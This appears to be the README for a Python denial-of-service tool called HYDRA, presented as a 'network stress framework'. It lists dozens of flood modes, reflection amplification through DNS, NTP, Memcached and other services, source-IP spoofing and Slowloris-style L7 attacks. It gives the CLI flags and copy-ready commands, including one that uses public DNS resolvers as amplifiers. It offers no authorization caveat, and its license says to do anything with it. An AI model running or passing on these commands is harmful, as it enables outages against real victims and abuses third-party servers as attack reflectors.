# HYDRA v2.1 — Apex Network Stress Framework

```
╔══════════════════════════════════════════════════════════════════════════════╗
║  HYDRA v2.1 — APEX NETWORK STRESS FRAMEWORK  +  GUI                        ║
║                                                                              ║
║  L3: TCP(SYN/ACK/RST/FIN/XMAS/NULL/wSYN/ACKstorm/ECN/URG/Frag/Mimic)      ║
║      UDP(flood/frag/pseudo-DNS/pseudo-NTP/pseudo-QUIC/junk-port-sweep)      ║
║      ICMP(echo/unreachable/redirect/timestamp/smurf/oversized)              ║
║  AMP: DNS · NTP · Memcached · CHARGEN · SSDP · SNMP · LDAP · RDP · CLDAP  ║
║  L7:  Slowloris · RUDY · HTTP-flood · TLS-flood · HTTP/2-RST · WebSocket   ║
║  GUI: Run with --gui flag or no arguments for the GUI                       ║
╚══════════════════════════════════════════════════════════════════════════════╝
```

Multi-vector network stress testing framework with both a full CLI and a dark-themed tkinter GUI. Raw socket crafting at L3/L4, amplification vector support, and L7 application-layer attack modes — all in a single Python file.

---

## Features

### L3 / L4 Vectors
| Protocol | Modes |
|----------|-------|
| **TCP** | SYN, ACK, RST, FIN, XMAS, NULL, wSYN, ACK Storm, ECN, URG, Fragmented, Mimic |
| **UDP** | Flood, Fragment, Pseudo-DNS, Pseudo-NTP, Pseudo-QUIC, Junk Port Sweep |
| **ICMP** | Echo, Unreachable, Redirect, Timestamp, Smurf, Oversized |

### Amplification Vectors
DNS · NTP · Memcached · CHARGEN · SSDP · SNMP · LDAP · RDP · CLDAP

### L7 Application Layer
Slowloris · RUDY · HTTP Flood · TLS Flood · HTTP/2 RST · WebSocket

### Payload Engine
- 256-slot pre-randomized payload pool (up to 65507 bytes each)
- DNS query, NTP monlist, SNMP GetBulk, Memcached stats, CHARGEN, SSDP M-SEARCH, LDAP SearchRequest, RDP connect, QUIC Initial, WebSocket handshake payloads
- Incremental, pattern, and random payload modes

### Infrastructure
- IP source spoofing with reserved-range filtering
- TTL randomization (32/64/128/255)
- TCP fragmentation with configurable fragment size
- Burst mode with interval control
- Threaded stats engine — pps, Mbps, error rate, elapsed
- JSON stats export
- CIDR target expansion with optional host limit

---

## Requirements

```
Python 3.11+
root / Administrator privileges (raw socket)
Linux recommended (Windows supported, some modes degraded)
```

Optional packages (some modes require them):

```
pip install scapy cryptography requests
```

---

## Installation

```bash
git clone https://github.com/yourname/hydra2.git
cd hydra2
pip install -r requirements.txt   # optional deps
```

---

## Usage

### GUI (default when no args given)

```bash
sudo python hydra2.py
# or explicitly:
sudo python hydra2.py --gui
```

### CLI

```bash
sudo python hydra2.py -t targets.txt -m syn -T 32 -d 60
```

---

## CLI Reference

### Targeting

| Flag | Default | Description |
|------|---------|-------------|
| `-t`, `--targets` | `targets.txt` | Target file (IPs, hostnames, CIDRs) |
| `-p`, `--port` | `80` | Destination port |
| `--port-range` | `1-65535` | Port range for randomized dst port |
| `--no-rand-port` | — | Disable port randomization |
| `--cidr-limit` | `0` (unlimited) | Max hosts to expand per CIDR |

### Rate Control

| Flag | Default | Description |
|------|---------|-------------|
| `-r`, `--rate` | `100000` | Packets per second per thread |
| `-T`, `--threads` | `32` | Worker threads per target per vector |
| `--burst` | `0` (off) | Burst packet count |
| `--burst-interval` | `0.5` | Seconds between bursts |
| `-d`, `--duration` | `0` (∞) | Run duration in seconds |

### Packet Crafting

| Flag | Default | Description |
|------|---------|-------------|
| `-m`, `--mode` | `both` | Attack mode (see modes table below) |
| `-s`, `--size` | `1024` | Payload size in bytes |
| `--no-spoof` | — | Disable IP source spoofing |
| `--no-rand-ttl` | — | Use fixed TTL 64 |
| `--fragment` | — | Enable IP fragmentation |
| `--frag-size` | `8` | Fragment size (8-byte units) |
| `--tcp-window` | `65535` | TCP window size |
| `--tcp-mss` | `1460` | TCP MSS option value |

### L7

| Flag | Default | Description |
|------|---------|-------------|
| `--http-host` | — | HTTP Host header value |
| `--http-path` | `/` | HTTP request path |
| `--http-method` | `GET` | HTTP method |
| `--tls-port` | `443` | Port for TLS-based modes |
| `--slowloris-conns` | `500` | Concurrent Slowloris connections |

### Amplification

| Flag | Description |
|------|-------------|
| `--amp-servers` | Comma-separated amplifier IPs |
| `--dns-resolvers` | DNS resolver IPs for DNS amp |
| `--ntp-servers` | NTP server IPs for NTP amp |

### Output

| Flag | Default | Description |
|------|---------|-------------|
| `--stats-interval` | `1.0` | Stats print interval (seconds) |
| `--output-json` | — | Write final stats to JSON file |
| `--max-errors` | `50000` | Error threshold before thread exits |
| `--send-buf` | `8388608` | Socket send buffer size |
| `-v`, `--verbose` | — | Verbose logging |

---

## Attack Modes

```
syn          TCP SYN flood
ack          TCP ACK flood
rst          TCP RST flood
fin          TCP FIN flood
xmas         TCP XMAS (FIN+PSH+URG)
null         TCP NULL (no flags)
wsyn         TCP SYN with large window
ackstorm     TCP ACK storm variant
ecn          TCP ECN flood
urg          TCP URG flood
frag_tcp     Fragmented TCP
mimic        TCP mimicking real traffic
udp          UDP flood
udp_frag     Fragmented UDP
pseudo_dns   UDP pseudo-DNS payload
pseudo_ntp   UDP pseudo-NTP payload
pseudo_quic  UDP QUIC Initial packet
junk_sweep   UDP junk port sweep
icmp_echo    ICMP Echo Request flood
icmp_unreach ICMP Destination Unreachable
icmp_redir   ICMP Redirect
icmp_ts      ICMP Timestamp
smurf        ICMP Smurf (broadcast src)
icmp_over    Oversized ICMP
dns_amp      DNS amplification
ntp_amp      NTP monlist amplification
memcached    Memcached stats amplification
chargen      CHARGEN amplification
ssdp         SSDP M-SEARCH amplification
snmp         SNMP GetBulk amplification
ldap         LDAP SearchRequest amplification
rdp_amp      RDP amplification
cldap        CLDAP amplification
slowloris    Slowloris connection exhaustion
rudy         R-U-Dead-Yet slow POST
http_flood   HTTP request flood
tls_flood    TLS handshake flood
h2rst        HTTP/2 RST_STREAM flood
websocket    WebSocket upgrade flood
both         TCP SYN + UDP flood (default)
```

---

## Target File Format

One entry per line. Supports IPs, hostnames, and CIDR notation:

```
192.168.1.1
10.0.0.0/24
target.example.com
203.0.113.50
```

---

## Examples

```bash
# SYN flood, 60 seconds, 64 threads
sudo python hydra2.py -t targets.txt -m syn -T 64 -d 60

# UDP fragmentation flood, randomized ports, verbose
sudo python hydra2.py -t targets.txt -m udp_frag --fragment -v

# DNS amplification with custom resolvers
sudo python hydra2.py -t targets.txt -m dns_amp \
  --dns-resolvers 8.8.8.8,1.1.1.1 -d 30

# Slowloris on port 443, 1000 connections
sudo python hydra2.py -t targets.txt -m slowloris \
  --tls-port 443 --slowloris-conns 1000

# HTTP flood with host header, export stats
sudo python hydra2.py -t targets.txt -m http_flood \
  --http-host example.com --http-path /api/v1 \
  --output-json stats.json -d 120

# All vectors combined (both), burst mode
sudo python hydra2.py -t targets.txt -m both \
  --burst 5000 --burst-interval 0.25 -T 32
```

---

## File Structure

```
hydra2/
├── hydra2.py          # Main script — everything lives here
├── start.bat          # Windows launcher
├── targets.txt        # Target list (create your own)
├── requirements.txt   # Optional Python dependencies
└── README.md
```

---

## Stats Output

Live stats print every `--stats-interval` seconds:

```
[12:34:56] [INFO]  pps: 2,847,391 | Mbps: 23,145.2 | pkts: 142,369,550 | errors: 0 | elapsed: 50s
```

JSON export format (`--output-json stats.json`):

```json
{
  "total_pkts": 142369550,
  "total_bytes": 2893257216000,
  "errors": 0,
  "elapsed": 50.0,
  "avg_pps": 2847391,
  "avg_mbps": 23145.2
}
```

---

## Platform Notes

- **Linux**: full functionality, raw sockets work without additional setup when run as root
- **Windows**: run as Administrator; some raw socket modes may be restricted by the OS — GUI mode works fully on Windows
- **macOS**: raw socket support varies; GUI mode works; some L3 modes may require disabling SIP

---

## License

Do whatever you want with it.
